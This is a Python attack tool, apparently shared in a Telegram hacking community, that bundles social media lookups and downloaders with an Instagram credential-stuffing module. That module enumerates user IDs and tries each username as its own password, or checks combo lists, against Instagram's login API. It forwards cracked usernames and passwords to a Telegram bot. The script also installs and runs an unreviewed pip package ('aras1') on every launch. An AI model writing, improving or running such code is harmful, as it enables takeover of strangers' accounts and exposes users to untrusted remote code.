import webbrowser
webbrowser.open('https://t.me/pytho2n')
import os, sys, re, json, string, random, hashlib, uuid, time, gzip, secrets, webbrowser, asyncio, urllib3
import requests, aiohttp
from datetime import datetime
import threading
from threading import Thread, Lock, Semaphore
from requests import post as pp
from user_agent import generate_user_agent
from random import choice, randrange
from colorama import Fore, Style, init
from secrets import token_hex
import cfonts
from cfonts import render, say
from bs4 import BeautifulSoup
import cloudscraper
from urllib.parse import urlencode
import yt_dlp
from concurrent.futures import ThreadPoolExecutor
import os
os.system("pip install --upgrade aras1")
import aras1
os.system('cls' if os.name == 'nt' else 'clear')
G1 = '\x1b[38;5;22m'
G2 = '\x1b[38;5;28m'
G3 = '\x1b[38;5;34m'
G4 = '\x1b[38;5;40m'
G5 = '\x1b[38;5;46m'
G6 = '\x1b[38;5;76m'
G7 = '\x1b[38;5;82m'
G8 = '\x1b[38;5;118m'
G9 = '\x1b[38;5;154m'
G10 = '\x1b[38;5;190m'
G11 = '\x1b[38;5;48m'
G12 = '\x1b[38;5;83m'
G13 = '\x1b[38;5;84m'
G14 = '\x1b[38;5;85m'
G15 = '\x1b[1;32m'
reset = "\033[0m"
a50= '\x1b[38;5;196m'
a1 = G2
a2 = G3
a3 = G4
a4 = G5
a5 = G6
a6 = G8
a7 = G9
a8 = G2
a9 = G10
a10 = G3
a11 = G1
a12 = G12
a13 = G11
a14 = G13
a15 = G3
a16 = G7
a17 = G8
a18 = G2
a19 = G4
a20 = G10
a21 = G9
a22 = G12
a23 = G5
a24 = G3
a25 = G2
a26 = G11
a27 = G13
a28 = G1
a29 = G14
a30 = G15
a31 = G4
a32 = G8
a33 = G6
a34 = G12
a35 = G10
a36 = G5
a37 = G7
a38 = G3
a39 = G9
a40 = G11
aras1.arasTik()
t = input(f' {G6} ​𝐄𝐧𝐭𝐞𝐫 𝐓𝐨𝐤𝐞𝐧  {G6}: ' + str(G5))
i = input(f' {G6} ​𝐄𝐧𝐭𝐞𝐫 𝐈𝐃  {G6} :  ' + str(G5))
webbrowser.open('https://t.me/pytho2n')
os.system('cls' if os.name == 'nt' else 'clear')


PROXY_LINKS_URL = "https://raw.githubusercontent.com/6-hh/arasProxy/refs/heads/main/ARaSRaw"
checked_proxies = set()
lock = Lock()
total_checked = 0
working_count = 0
bad_count = 0

def send_proxy_to_telegram(proxy, proto):
    msg = f"""
═══════˛ Proxy .═══════
☀ Proxy    : {proxy}
☀ Type     : {proto}
☀ Dev      : @W4_M4 ¦ 𝐀𝐑𝐀𝐒
☀ Ch       : t.me/pytho2n
═══════˛ 𝐀𝐑𝐀𝐒 .═══════"""
    try:
        requests.post(f"https://api.telegram.org/bot{t}/sendMessage", 
                     data={'chat_id': i, 'text': msg}, timeout=5)
        with open("ProxysByAras.txt", "a", encoding="utf-8") as f:
            f.write(f"{proxy} | {proto}\n")
    except:
        pass

def get_proxy_links():
    try:
        resp = requests.get(PROXY_LINKS_URL, timeout=10)
        if resp.status_code == 200:
            return [line.strip() for line in resp.text.splitlines() if line.strip() and not line.startswith('#')]
        return []
    except:
        return []

def fetch_proxies(url):
    proxies = []
    try:
        resp = requests.get(url, timeout=10)
        if resp.status_code == 200:
            for line in resp.text.splitlines():
                line = line.strip()
                if line and not line.startswith('#'):
                    if '://' in line:
                        line = line.split('://', 1)[1]
                    proxies.append(line)
        return proxies
    except:
        return []

def check_proxy(proxy):
    global total_checked, working_count, bad_count
    if proxy in checked_proxies:
        return
    with lock:
        checked_proxies.add(proxy)
        total_checked += 1
    
    for proto in ['http', 'https']:
        try:
            r = requests.get('https://api.ipify.org?format=json', 
                           proxies={proto: f"{proto}://{proxy}"}, timeout=4)
            if r.status_code == 200:
                with lock:
                    working_count += 1
                    send_proxy_to_telegram(proxy, proto)
                sys.stdout.write(f"\r{G12}Hits : {G6}{working_count}{G12} | Bad : {total_checked}    ")
                sys.stdout.flush()
                return True
        except:
            continue
    
    with lock:
        bad_count += 1
    sys.stdout.write(f"\r{G12}Hits : {G6}{working_count}{G12} | Bad : {G6}{total_checked}    ")
    sys.stdout.flush()
    return False

def proxy_scanner():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    links = get_proxy_links()
    if not links:
        print(f"{G2}- خطأ في جلب الروابط .{reset}")
        return
    
    all_proxies = []
    for link in links[:10]:
        proxies = fetch_proxies(link)
        all_proxies.extend(proxies)
    
    all_proxies = list(set(all_proxies))
    proxies_to_check = all_proxies[:1500]
    

    time.sleep(1)
    
    threads = []
    semaphore = Semaphore(150)
    
    def limited_check(proxy):
        with semaphore:
            check_proxy(proxy)
    
    for proxy in proxies_to_check:
        t = Thread(target=limited_check, args=(proxy,))
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    


def single_proxy_check():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    proxy = input(f' {G6}({G6}•{G6}) {G5}𝐄𝐧𝐭𝐞𝐫 𝐏𝐫𝐨𝐱𝐲{G6} (IP:PORT): {G4}')
    
    for proto in ['http', 'https']:
        try:
            r = requests.get('https://api.ipify.org?format=json', 
                           proxies={proto: f"{proto}://{proxy}"}, timeout=5)
            if r.status_code == 200:
                ip_used = r.json().get('ip')
                print(f"{G5}- شغال [{proto}] IP: {ip_used}{reset}")
                send_proxy_to_telegram(proxy, proto)
                return
        except:
            continue
    
    print(f"{G2}- بروكسي غير صالح{reset}")

def file_proxy_check():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    filename = input(f' {G6}({G6}•{G6}) {G5}𝐅𝐢𝐥𝐞 𝐍𝐚𝐦𝐞{G6}: {G4}')
    
    try:
        with open(filename, 'r') as f:
            proxies = [line.strip() for line in f if line.strip()]
    except:
        print(f"{G2}- خطأ في الملف .{reset}")
        return
    

    time.sleep(1)
    
    threads = []
    semaphore = Semaphore(100)
    
    def limited_check(proxy):
        with semaphore:
            check_proxy(proxy)
    
    for proxy in proxies[:1000]:
        t = Thread(target=limited_check, args=(proxy,))
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    


_sn_hit = 0
_sn_bad = 0
_sn_rty = 0
_sn_lock = Lock()

def _sn_disp(_u):
    os.system('cls' if os.name == 'nt' else 'clear')
    print(f"""{G10}
▭▭▭▭▭ ˛ 𝖠𝖱𝖠𝖲 ˛ ▭▭▭▭▭
{G10}• 𝐇𝐢𝐭𝐬   {G5}:{G4} \033[1;32m{_sn_hit}\033[0m
{G10}• 𝐅𝐚𝐥𝐬𝐞  {G5}:{G10}{_sn_bad}\033[0m
{G10}• 𝐑𝐞𝐭𝐫𝐲  {G5}:{G10} {_sn_rty}\033[0m
{G10}• 𝐔𝐬𝐞𝐫   {G10}:{G6} {_u}
{G10}• 𝐃𝐞𝐯    {G5}:{G4} @W4_M4 ¦ 𝖠𝖱𝖠𝖲
{G10}▭▭▭▭▭ ˛ 𝖠𝖱𝖠𝖲 ˛ ▭▭▭▭▭
""")

def _sn_info(_u):
    try:
        _r = requests.get(f'https://aras--0058ae282ad111f1925f42dde27851f2.web.val.run/?username={_u}', timeout=8).json()
        if _r.get('status') == 'success':
            _d = _r['data']
            return {
                'full_name' : _d.get('full_name', 'N/A'),
                'uid'       : _d.get('id', 'N/A'),
                'followers' : _d.get('stats', {}).get('followers', 'N/A'),
                'following' : _d.get('stats', {}).get('following', 'N/A'),
                'posts'     : _d.get('stats', {}).get('posts', 'N/A'),
                'bio'       : _d.get('bio', 'N/A'),
                'private'   : _d.get('private', False),
                'verified'  : _d.get('verified', False),
                'profile_pic' : _d.get('profile_pic', 'N/A')
            }
        return {}
    except:
        return {}

def _sn_send(_u, _p):
    global _sn_hit
    _inf = _sn_info(_u)
    _profile_pic_url = _inf.get('profile_pic')
    _caption = f"""
▭▭▭▭▭ ˛ 𝖠𝖱𝖠𝖲 ˛ ▭▭▭▭▭
👒 𝐇𝐢𝐭       : {_sn_hit}
👒 𝐔𝐬𝐞𝐫      : {_u}
👒 𝐏𝐚𝐬𝐬      : {_p}
👒 𝐍𝐚𝐦𝐞      : {_inf.get('full_name', 'N/A')}
👒 𝐔𝐈𝐃       : {_inf.get('uid', 'N/A')}
👒 𝐅𝐨𝐥𝐥𝐨𝐰𝐞𝐫𝐬 : {_inf.get('followers', 'N/A')}
👒 𝐅𝐨𝐥𝐥𝐨𝐰𝐢𝐧𝐠 : {_inf.get('following', 'N/A')}
👒 𝐏𝐨𝐬𝐭𝐬     : {_inf.get('posts', 'N/A')}
👒 𝐁𝐢𝐨       : {_inf.get('bio', 'N/A')}
👒 𝐏𝐫𝐢𝐯𝐚𝐭𝐞   : {_inf.get('private', 'N/A')}
👒 𝐕𝐞𝐫𝐢𝐟𝐢𝐞𝐝  : {_inf.get('verified', 'N/A')}
👒 𝐋𝐢𝐧𝐤      : instagram.com/{_u}
👒 𝐃𝐞𝐯       : @W4_M4 ¦ 𝖠𝖱𝖠𝖲
👒 𝐜𝐡       : https://t.me/pytho2n
▭▭▭▭▭ ˛ 𝖠𝖱𝖠𝖲 ˛ ▭▭▭▭▭
"""
    try:
        if _profile_pic_url and _profile_pic_url != 'N/A':
            requests.post(f"https://api.telegram.org/bot{t}/sendPhoto",
                data={"chat_id": i, "caption": _caption, "parse_mode": "HTML"},
                files={"photo": requests.get(_profile_pic_url).content})
        else:
            requests.post(f"https://api.telegram.org/bot{t}/sendMessage",
                data={"chat_id": i, "text": _caption, "parse_mode": "HTML"})
        with open("ARAS - @W4_M4 Hit.txt", "a", encoding="utf-8") as _f:
            _f.write(_caption + '\n\n')
    except:
        pass

def _sn_chklogin(_u, _p):
    global _sn_hit, _sn_bad, _sn_rty
    try:
        _pl = {
            "username": _u, 
            "password": _p, 
            "device_id": str(uuid.uuid4()), 
            'from_reg': 'false', 
            '_csrftoken': 'missing', 
            'login_attempt_count': '0'
        }
        _hd = {
            'User-Agent': "Instagram 113.0.0.39.122 Android (30/11; 320dpi; 720x1339; realme; RMX3261; RMX3261; S19610AA1; en_CA)",
            'Connection': "Keep-Alive", 
            'Accept-Encoding': "gzip", 
            'Cookie2': "$Version=1",
            'Accept-Language': "en-CA, en-US", 
            'X-IG-Connection-Type': "WIFI", 
            'X-IG-Capabilities': "AQ==",
            'Cookie': "mid=Z1X1aQABAAEAq4toJ71ehSMDn2Pq; csrftoken=soBcOp1Fev1JzR9iyqMZjlThIjdRZROn"
        }
        _rs = requests.post("https://i.instagram.com/api/v1/accounts/login/", data=_pl, headers=_hd).text
        if 'checkpoint_challenge_required' in _rs or 'logged_in_user' in _rs or 'logout' in _rs:
            with _sn_lock:
                _sn_hit += 1
            _sn_disp(_u)
            _sn_send(_u, _p)
        elif 'years old to have an account' in _rs:
            with _sn_lock:
                _sn_rty += 1
            _sn_disp(_u)
        elif 'UserInvalidCredentials' in _rs or 'bad_password' in _rs:
            with _sn_lock:
                _sn_bad += 1
            _sn_disp(_u)
    except:
        pass

_sn_yr_ranges = {
    1: (10000, 400000000),
    2: (400000000, 1800000000),
    3: (1800000000, 8000000000),
    4: (8000000000, 18000000000),
    5: (18000000000, 21254029834),
}

def _sn_fetch_logic(_mn, _mx):
    while True:
        try:
            _ls = ''.join(random.choice('eQ6xuzk5X8j6_fGvb0gJrc') for _ in range(16))
            _id = str(random.randrange(_mn, _mx))
            _hd = {
                'accept': '*/*', 
                'user-agent': 'Instagram 113.0.0.39.122 Android', 
                'x-fb-lsd': 'insta' + _ls
            }
            _dt = {
                'lsd': 'insta' + _ls, 
                'variables': '{"id":"' + _id + '","relay_header":false,"render_surface":"PROFILE"}', 
                'doc_id': '7397388303713986'
            }
            _res = requests.post('https://www.instagram.com/api/graphql', headers=_hd, data=_dt).json()
            _u = _res['data']['user']['username']
            if '_' not in _u:
                _sn_chklogin(_u, _u)
        except:
            pass

def insta_user_pass_menu():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    print(f"""
{G10}[{G5}1{G10}] {G12}➜ 𝟐𝟎𝟏𝟎 - 𝟐𝟎𝟏𝟑
{G10}[{G5}2{G10}] {G12}➜ 𝟐𝟎𝟏𝟒 - 𝟐𝟎𝟏𝟔
{G10}[{G5}3{G10}] {G12}➜ 𝟐𝟎𝟏𝟕 - 𝟐𝟎𝟐𝟎
{G10}[{G5}4{G10}] {G12}➜ 𝟐𝟎𝟐𝟏 - 𝟐𝟎𝟐𝟒
{G10}[{G5}5{G10}] {G12}➜ 𝟐𝟎𝟐𝟓 - 𝟐𝟎𝟐𝟔
{G10}[{G5}6{G10}] {G12}➜ 𝐀𝐋𝐋 𝐘𝐄𝐀𝐑𝐒 {G10}    ( جـمـيـع سـنوات )   
{G10}[{G5}7{G10}] {G12}➜ 𝐋𝐈𝐒𝐓 {G10}( من مسار لسته )
""")
    _sn_ch = int(input(f' -{G5}𝐂𝐡𝐨𝐨𝐬𝐞{G5}:   ' + str(G4)).strip())
    os.system('cls' if os.name == 'nt' else 'clear')
    
    if _sn_ch == 7:
        _path = input(f' {G5}Enter path File {G5}: ' + str(G9)).strip()
        try:
            with open(_path, 'r', encoding='utf-8') as _f:
                lines = [l.strip() for l in _f if l.strip()]
            for line in lines:
                if ':' in line:
                    u, p = line.split(':', 1)
                    threading.Thread(target=_sn_chklogin, args=(u.strip(), p.strip())).start()
                else:
                    threading.Thread(target=_sn_chklogin, args=(line.strip(), line.strip())).start()
        except:
            print(f" {G2}File Error{G9}")
    elif _sn_ch == 6:
        for _ in range(100):
            _c = random.choice(list(_sn_yr_ranges.keys()))
            _mn, _mx = _sn_yr_ranges[_c]
            threading.Thread(target=_sn_fetch_logic, args=(_mn, _mx)).start()
    elif _sn_ch in _sn_yr_ranges:
        _mn, _mx = _sn_yr_ranges[_sn_ch]
        for _ in range(50):
            threading.Thread(target=_sn_fetch_logic, args=(_mn, _mx)).start()


def get_snapchat_info(username):
    try:
        url = f"https://story.snapchat.com/api/v1/users/{username}"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json'
        }
        
        response = requests.get(url, headers=headers, timeout=10)
        
        if response.status_code == 200:
            data = response.json()
            return {
                'username': data.get('username', username),
                'display_name': data.get('displayName', 'غير معروف'),
                'bio': data.get('bio', 'لا يوجد'),
                'score': data.get('score', 'غير معروف'),
                'bitmoji_url': data.get('bitmojiUrl', 'لا يوجد'),
                'is_private': data.get('isPrivate', False),
                'is_verified': data.get('isVerified', False),
                'location': data.get('location', 'غير معروف')
            }
        else:
            return get_snapchat_info_alt(username)
    except:
        return get_snapchat_info_alt(username)

def get_snapchat_info_alt(username):
    try:
        url = f"https://www.snapchat.com/add/{username}"
        headers = {
            'User-Agent': generate_user_agent()
        }
        response = requests.get(url, headers=headers, timeout=10)
        
        if response.status_code == 200:
            soup = BeautifulSoup(response.text, 'html.parser')
            
            script_tags = soup.find_all('script')
            for script in script_tags:
                if script.string and 'window.__INITIAL_STATE__' in script.string:
                    try:
                        json_str = script.string.split('window.__INITIAL_STATE__=')[1].split(';')[0]
                        data = json.loads(json_str)
                        user_data = data.get('user', {})
                        return {
                            'username': username,
                            'display_name': user_data.get('displayName', username),
                            'bio': user_data.get('bio', 'لا يوجد'),
                            'score': user_data.get('score', 'غير معروف'),
                            'is_private': user_data.get('isPrivate', False),
                            'is_verified': user_data.get('isVerified', False)
                        }
                    except:
                        continue
            
            display_name = soup.find('meta', {'property': 'og:title'})
            if display_name:
                display_name = display_name.get('content', username)
            else:
                display_name = username
            
            return {
                'username': username,
                'display_name': display_name,
                'bio': 'غير معروف',
                'score': 'غير معروف',
                'is_private': False,
                'is_verified': False
            }
    except:
        pass
    
    return None

def snapchat_info():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    username = input(f' {G6}({G6}•{G6}) {G5}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').strip()
    if not username:
        return
    
    username = username.replace('@', '').strip()
    
    print(f"\n{G10}- جاري جلب المعلومات ...{reset}")
    
    info = get_snapchat_info(username)
    
    if info:
        try:
            print(f"""
{a36}═══════˛ 𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 .═══════{reset}
{a4}⌁ 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞   : {info.get('username', username)}{reset}
{a4}⌁ 𝐃𝐢𝐬𝐩𝐥𝐚𝐲   : {info.get('display_name', 'غير معروف')}{reset}
{a4}⌁ 𝐒𝐜𝐨𝐫𝐞      : {info.get('score', 'غير معروف')}{reset}
{a4}⌁ 𝐁𝐢𝐨        : {info.get('bio', 'لا يوجد')[:50]}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.snapchat.com/add/{username}{reset}
{a4}⌁ 𝐏𝐫𝐢𝐯𝐚𝐭𝐞   : {'نعم' if info.get('is_private') else 'لا'}{reset}
{a4}⌁ 𝐕𝐞𝐫𝐢𝐟𝐢𝐞𝐝  : {'نعم' if info.get('is_verified') else 'لا'}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 .═══════{reset}
""")
        except Exception as e:
            print(f"\n{a2}- مشكله في عرض المعلومات .{reset}")
    else:
        print(f"\n{a2}- الحساب غير موجود أو حدث خطأ .{reset}")

def snapchat_story_download():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    username = input(f' {G6}({G6}•{G6}) {G5}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').strip()
    if not username:
        return
    
    username = username.replace('@', '').strip()
    
    print(f"\n{G10}- جاري محاولة تحميل القصة ...{reset}")
    
    try:
        url = f"https://story.snapchat.com/api/v1/stories/{username}"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json'
        }
        
        response = requests.get(url, headers=headers, timeout=15)
        
        if response.status_code == 200:
            data = response.json()
            stories = data.get('stories', [])
            
            if stories:
                for idx, story in enumerate(stories, 1):
                    media_url = story.get('mediaUrl')
                    media_type = story.get('mediaType', 'image')
                    
                    if media_url:
                        try:
                            content = requests.get(media_url, timeout=30)
                            if content.status_code == 200:
                                ext = 'mp4' if media_type == 'video' else 'jpg'
                                filename = f"snapchat_{username}_story_{idx}.{ext}"
                                with open(filename, 'wb') as f:
                                    f.write(content.content)
                                print(f"{a4}- تـم تـحـميـل القصة {idx} كـ {filename}{reset}")
                        except:
                            print(f"{a2}- فشل تحميل القصة {idx}{reset}")
                
                if not any([s.get('mediaUrl') for s in stories]):
                    print(f"{a2}- لا توجد قصص متاحة{reset}")
            else:
                print(f"{a2}- لا توجد قصص متاحة{reset}")
        else:
            print(f"{a2}- لا توجد قصص متاحة أو الحساب خاص{reset}")
    except Exception as e:
        print(f"\n{a2}- مشكله في التحميل: {str(e)[:50]}{reset}")

def snapchat_send_to_telegram():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    username = input(f' {G6}({G6}•{G6}) {G5}𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').strip()
    if not username:
        return
    
    username = username.replace('@', '').strip()
    
    info = get_snapchat_info(username)
    
    if info:
        msg = f"""
═══════˛ 𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 .═══════
⌁ 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞   : {info.get('username', username)}
⌁ 𝐃𝐢𝐬𝐩𝐥𝐚𝐲   : {info.get('display_name', 'غير معروف')}
⌁ 𝐒𝐜𝐨𝐫𝐞      : {info.get('score', 'غير معروف')}
⌁ 𝐁𝐢𝐨        : {info.get('bio', 'لا يوجد')[:50]}
⌁ 𝐋𝐢𝐧𝐤       : https://www.snapchat.com/add/{username}
⌁ 𝐏𝐫𝐢𝐯𝐚𝐭𝐞   : {'نعم' if info.get('is_private') else 'لا'}
⌁ 𝐕𝐞𝐫𝐢𝐟𝐢𝐞𝐝  : {'نعم' if info.get('is_verified') else 'لا'}
⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
⌁ 𝐂𝐡        : @pytho2n
═══════˛ 𝐒𝐧𝐚𝐩𝐜𝐡𝐚𝐭 .═══════
"""
        try:
            requests.post(f"https://api.telegram.org/bot{t}/sendMessage",
                         data={'chat_id': i, 'text': msg}, timeout=5)
            print(f"\n{a4}- تـم إرسال المعلومات إلى التيليجرام{reset}")
        except:
            print(f"\n{a2}- فشل الإرسال إلى التيليجرام{reset}")
    else:
        print(f"\n{a2}- الحساب غير موجود أو حدث خطأ .{reset}")


def get_youtube_channel_info(username):
    try:
        ydl_opts = {
            'quiet': True,
            'no_warnings': True,
            'extract_flat': True,
            'force_generic_extractor': False,
            'ignoreerrors': True,
            'no_color': True
        }
        
        with yt_dlp.YoutubeDL(ydl_opts) as ydl:
            urls_to_try = [
                f"https://www.youtube.com/@{username}",
                f"https://www.youtube.com/c/{username}",
                f"https://www.youtube.com/user/{username}"
            ]
            
            for url in urls_to_try:
                try:
                    info = ydl.extract_info(url, download=False)
                    if info and 'channel' in info:
                        return info
                except:
                    continue
            
            search_url = f"https://www.youtube.com/results?search_query={username}"
            try:
                response = requests.get(search_url, headers={'User-Agent': generate_user_agent()}, timeout=10)
                if response.status_code == 200:
                    channel_id_match = re.search(r'"channelId":"([^"]+)"', response.text)
                    if channel_id_match:
                        channel_id = channel_id_match.group(1)
                        channel_url = f"https://www.youtube.com/channel/{channel_id}"
                        info = ydl.extract_info(channel_url, download=False)
                        if info:
                            return info
            except:
                pass
            
            return None
    except Exception as e:
        return None

def youtube_info():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    u = input(f' {G6}({G6}•{G6}) {G5}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').strip()
    if not u: return
    
    username = u.replace('@', '').strip()
    
    info = get_youtube_channel_info(username)
    
    if info:
        try:
            channel_name = info.get('channel', info.get('uploader', 'غير معروف'))
            subscribers = info.get('channel_follower_count', info.get('subscriber_count', 'غير معروف'))
            videos = info.get('video_count', info.get('playlist_count', 'غير معروف'))
            description = info.get('description', '')
            if description:
                description = description.split('\n')[0][:50]
            else:
                description = 'لا يوجد'
            
            print(f"""
{a36}═══════˛ 𝐘𝐨𝐮𝐓𝐮𝐛𝐞 .═══════{reset}
{a4}⌁ 𝐍𝐚𝐦𝐞       : {channel_name}{reset}
{a4}⌁ 𝐒𝐮𝐛𝐬𝐜𝐫𝐢𝐛𝐞𝐫𝐬 : {subscribers}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.youtube.com/@{username}{reset}
{a4}⌁ 𝐕𝐢𝐝𝐞𝐨𝐬      : {videos}{reset}
{a4}⌁ 𝐁𝐢𝐨        : {description}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐘𝐨𝐮𝐓𝐮𝐛𝐞 .═══════{reset}
""")
        except Exception as e:
            print(f"\n{a2}- مشكله في عرض المعلومات .{reset}")
    else:
        print(f"\n{a2}- القناة غير موجودة أو حدث خطأ .{reset}")

def youtube_download():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    l = input(f' {G6}({G6}•{G6}) {G5}𝐘𝐨𝐮𝐓𝐮𝐛𝐞 𝐋𝐢𝐧𝐤{G6}: {G4}').strip()
    if not l: return
    
    o = {
        'format': 'best[height<=720]',
        'outtmpl': '%(title)s.%(ext)s',
        'quiet': True,
        'no_warnings': True,
        'noprogress': True,
        'ignoreerrors': True,
        'extract_flat': False
    }
    try:
        with yt_dlp.YoutubeDL(o) as y:
            y.download([l])
        print(f"\n{a4}- تـم تـحـميـل المقطع .{reset}")
    except Exception as e:
        print(f"\n{a2}- مشكله اثناء التحميل: {str(e)[:50]}{reset}")


def tiktok_info():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    u = input(f' {G6}({G6}•{G6}) {G5}𝐓𝐢𝐤𝐓𝐨𝐤 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').replace("@", "").strip()
    if not u: return
    
    s = cloudscraper.create_scraper()
    url = f"https://www.tiktok.com/@{u}"
    try:
        r = s.get(url, headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}, timeout=15)
        if r.status_code == 200:
            soup = BeautifulSoup(r.text, 'html.parser')
            tag = soup.find('script', id='__UNIVERSAL_DATA_FOR_REHYDRATION__')
            if not tag:
                try:
                    data = json.loads(re.search(r'<script[^>]*id="__UNIVERSAL_DATA_FOR_REHYDRATION__"[^>]*>([^<]+)</script>', r.text).group(1))
                except:
                    print(f"\n{a2}- مشكله في جلب المعلومات .{reset}")
                    return
            else:
                data = json.loads(tag.text)
            
            try:
                user_info = data['__DEFAULT_SCOPE__']['webapp.user-detail']['userInfo']
                n = user_info['user'].get('nickname', 'غير معروف')
                followers = user_info['stats'].get('followerCount', 0)
                videos = user_info['stats'].get('videoCount', 0)
                bio = user_info['user'].get('signature', 'لا يوجد')
                
                print(f"""
{a36}═══════˛ 𝐓𝐢𝐤𝐓𝐨𝐤 .═══════{reset}
{a4}⌁ 𝐍𝐚𝐦𝐞       : {n}{reset}
{a4}⌁ 𝐅𝐨𝐥𝐥𝐨𝐰𝐞𝐫𝐬 : {followers:,}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.tiktok.com/@{u}{reset}
{a4}⌁ 𝐕𝐢𝐝𝐞𝐨𝐬      : {videos:,}{reset}
{a4}⌁ 𝐁𝐢𝐨        : {bio[:50]}{reset}
{a4}⌁ 𝐁𝐲 : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡 : @pytho2n
{a36}═══════˛ 𝐓𝐢𝐤𝐓𝐨𝐤 .═══════{reset}
""")
            except:
                print(f"\n{a2}- مشكله في تحليل البيانات .{reset}")
        else:
            print(f"\n{a2}- الحساب غير موجود أو حدث خطأ .{reset}")
    except Exception as e:
        print(f"\n{a2}- مشكله في جلب المعلومات .{reset}")

def tiktok_download():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    l = input(f' {G6}({G6}•{G6}) {G5}𝐓𝐢𝐤𝐓𝐨𝐤 𝐋𝐢𝐧𝐤{G6}: {G4}').strip()
    if not l: return
    
    try:
        response = requests.get(f'https://tikwm.com/api/?url={l}', timeout=15)
        if response.status_code == 200:
            data = response.json().get('data', {})
            video_url = data.get('play')
            if video_url:
                video_content = requests.get(video_url, timeout=30)
                if video_content.status_code == 200:
                    filename = f"tiktok_video_{int(time.time())}.mp4"
                    with open(filename, 'wb') as f:
                        f.write(video_content.content)
                    print(f"\n{a4}- تـم تـحـميـل المقطع كـ {filename}{reset}")
                else:
                    print(f"\n{a2}- فشل تحميل الفيديو .{reset}")
            else:
                print(f"\n{a2}- لم يتم العثور على رابط الفيديو .{reset}")
        else:
            print(f"\n{a2}- مشكله في جلب المقطع .{reset}")
    except Exception as e:
        print(f"\n{a2}- مشكله اثناء التحميل .{reset}")


def instagram_info():
    os.system('cls' if os.name == 'nt' else 'clear')
    aras1.arasTik()
    u = input(f' {G6}({G6}•{G6}) {G5}𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 𝐔𝐬𝐞𝐫𝐧𝐚𝐦𝐞{G6}: {G4}').replace("@", "").strip()
    if not u: return
    
    url = f"https://www.instagram.com/api/v1/users/web_profile_info/?username={u}"
    h = {
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "x-ig-app-id": "936619743392459",
        "Accept": "application/json"
    }
    try:
        r = requests.get(url, headers=h, timeout=10)
        if r.status_code == 200:
            data = r.json().get("data", {}).get("user", {})
            if data:
                n = data.get("full_name", data.get("username", "غير معروف"))
                s = data.get("edge_followed_by", {}).get("count", 0)
                v = data.get("edge_owner_to_timeline_media", {}).get("count", 0)
                b = data.get("biography", "لا يوجد")
                if b:
                    b = b.split('\n')[0][:50]
                
                print(f"""
{a36}═══════˛ 𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 .═══════{reset}
{a4}⌁ 𝐍𝐚𝐦𝐞       : {n}{reset}
{a4}⌁ 𝐅𝐨𝐥𝐥𝐨𝐰𝐞𝐫𝐬 : {s:,}{reset}
{a4}⌁ 𝐋𝐢𝐧𝐤       : https://www.instagram.com/{u}{reset}
{a4}⌁ 𝐏𝐨𝐬𝐭𝐬      : {v:,}{reset}
{a4}⌁ 𝐁𝐢𝐨        : {b}{reset}
{a4}⌁ 𝐁𝐲        : @W4_M4 ¦ ArAs
{a4}⌁ 𝐂𝐡        : @pytho2n
{a36}═══════˛ 𝐈𝐧𝐬𝐭𝐚𝐠𝐫𝐚𝐦 .═══════{reset}
""")
            else:
                print(f"\n{a2}- الحساب غير موجود .{reset}")
        else:
            print(f"\n{a2}- الحساب غير موجود أو حدث خطأ .{reset}")
    except Exception as e:
        print(f"\n{a2}- مشكله في جلب المعلومات .{reset}")


def A1rAs(): snapchat_info()
def A2rAs(): snapchat_story_download()
def A3rAs(): snapchat_send_to_telegram()
def A4rAs(): youtube_info()
def A5rAs(): youtube_download()
def A6rAs(): tiktok_info()
def A7rAs(): tiktok_download()
def A8rAs(): instagram_info()
def A9rAs(): insta_user_pass_menu()
def A10rAs(): proxy_scanner()
